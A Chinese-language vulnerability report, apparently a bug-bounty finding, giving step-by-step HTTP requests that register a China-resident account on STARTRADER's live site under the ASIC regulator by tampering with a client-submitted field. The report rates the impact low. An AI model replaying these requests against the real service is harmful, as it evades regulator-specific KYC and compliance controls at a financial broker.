# STARTRADER 注册：regulator 由客户端提交且不与 country 校验

## 前置条件
- 目标：`https://myaccount.startraderapac.com`（`/hgw` 网关），无需登录态。
- 自控一次性收信邮箱，能读到 STARTRADER 验证码邮件正文（6 位码）。
- 网关必需头：
  - `x-source: <HS256 JWT>`，payload `iss=pc`、`b=STAR`、`ct=<当前毫秒>`、`iat=<当前秒>`；secret 从前端公开主包现取，换构建会变（本条不存原值）。
  - `x-response-format: pc`
  - `Origin` / `Referer: https://myaccount.startraderapac.com`
- **必须直连**：`curl --noproxy '*'`，Python `requests(trust_env=False, proxies={})`；经本地 mitmproxy 出口会 SSL EOF 造成假阴性。

## 前端事实（取证依据）
现网 chunk `register.<hash>.js`：
- `handleSubmitParams(){... country: this.regForm.country, regulator: this.currentRegulator ...}` —— 两个字段都由前端放进注册体。
- `handleCountrySelect`: `Australia → ASIC`，`United Arab Emirates → SCA`，其余（含 China）→ `SVG`。
即中国用户本应只能拿到 `SVG`，服务端却接受 `ASIC`。

## 复现步骤

### 1) 发验证码
```http
POST /hgw/user-api/bsn/email/sendEmailVerificationCode HTTP/1.1
Host: myaccount.startraderapac.com
Content-Type: application/json
x-source: <HS256 JWT>
x-response-format: pc
Origin: https://myaccount.startraderapac.com

{"email":"<自控邮箱>","regulator":"SVG"}
```
→ `200 {"code":200,"msg":"Verification code sent to your email"}`
（此处 regulator 仅用于发信归属，不是必须一致项）

### 2) 取验证码
读邮件正文，取 `pointer-events:none` 锚文本里的 6 位数字。

### 3) 服务端加密 oracle（把篡改后的注册体原样加密）
```http
POST /hgw/user-api/bsn/registration/encryptText HTTP/1.1
Host: myaccount.startraderapac.com
Content-Type: application/json
x-source: <HS256 JWT>

{"userPassword":"<自设口令>","country":"China","province":"","source":"VFX","createDemo":false,"email":"<自控邮箱>","encrtType":1,"registerMode":"cp","websiteId":"ST_TG","firstLanguage":"en","regulator":"ASIC","inviteCode":"","apiTag":2,"emailVerificationCode":"<6位码>"}
```
→ `200 {"code":200,"msg":"Success","data":"<URL 编码密文>"}`
注意这里刻意让 `country=China` 与 `regulator=ASIC` 矛盾。

### 4) 注册（body 必须是上一步 data 的原文）
```http
POST /hgw/user-api/bsn/registration/register HTTP/1.1
Host: myaccount.startraderapac.com
Content-Type: text/plain;charset=UTF-8
x-source: <HS256 JWT>

<上一步 data 原文密文，不要再 URL 编码一次>
```
→ `200 {"code":200,"msg":"Success","data":{"crmUserId":<uid>,"regulator":"ASIC","registerMode":"cp","redirectUrl":"http://myaccount.startraderapac.com/?a=<token>"}}`

### 5) 换成登录会话
```http
POST /hgw/auth-api/login/customer/pc/to_login HTTP/1.1
Host: myaccount.startraderapac.com
Content-Type: application/json

{"a":"<redirectUrl 里的 a 值>","loginMode":"AFTER_REGISTER","utc":<毫秒>}
```
→ `data.regulator` = `sha256("ASIC")`；`xtoken` payload：`{"sub":"<uid>","brand":"STAR","regular":"ASIC"}`。

### 6) 口令重登验证持久性
`to_login` 用 `loginMode=EMAILPASSWORD` + `email` + `passwordLogin=<md5>` → 仍 `data.regulator=sha256("ASIC")`、payload `regular="ASIC"`。

### 7) 回读资料
```http
POST /hgw/user-api/bsn/user/clientProfile HTTP/1.1
Host: myaccount.startraderapac.com
xtoken: <上一步 xtoken>
Content-Type: application/json

{}
```
→ `{"code":200,"data":{"userId":<uid>,"userType":8,"accountType":8,"country":"China","countryCode":"CN"}}`

## 判据
- `country=China` + `regulator=ASIC` 被 200 接受，且 register 回显 `data.regulator="ASIC"`；
- to_login 的 `data.regulator` = `sha256("ASIC")`，xtoken payload `regular="ASIC"`；改口令重登后不变；
- clientProfile 仍显示 `country=China / countryCode=CN`，说明只改了监管归属，没改居住国；
- 对照基线：同流程 `regulator=SVG` → 另建一号，`data.regulator="SVG"`、to_login `data.regulator=sha256("SVG")`。
- 证伪条件：若服务端按 country 固定下发 regulator，矛盾组合应被拒或回显被改写为 SVG；实测 200 且全链路 ASIC，故不成立。

## 影响与边界
- 影响：账户法务实体/监管归属与真实居住国不符，可能规避 regulator 定向的 KYC/产品限制（属业务逻辑/合规控制失效）。
- 实测两个账号 `userType=8 / userTypeEnum=CLIENT`，**未取得角色提升、未取得任何鉴权或资金面收益**，故定级 low。
- 旁证/未隔离项：`apiTag=3`、`createDemo=true` 单独配错误验证码提交均回 `1010100009`（已过前置校验）；两者与 ASIC 组合、用有效码提交回 `1010100033 "Request parameter error"`（未建号），受账号上限 2 个约束未拆单项。`registerMode` 前端仅 `"cp"`，`"pc"` 变体 register 返回非 JSON 的 SPA HTML。

## 常见失败原因
- 走本地代理 → SSL EOF / 拿到代理页，判成接口不存在。
- 缺 `x-source` 或 `x-response-format` → 网关层拦截。
- 把 encryptText 的 data 再 URL 编码/包 JSON → register 报参数错误。
- 验证码过期或与 email 不匹配 → `1010100009`。
- 拿 SVG 基线对照时忘了换邮箱/并发超账号上限 → 第二个号建不出来。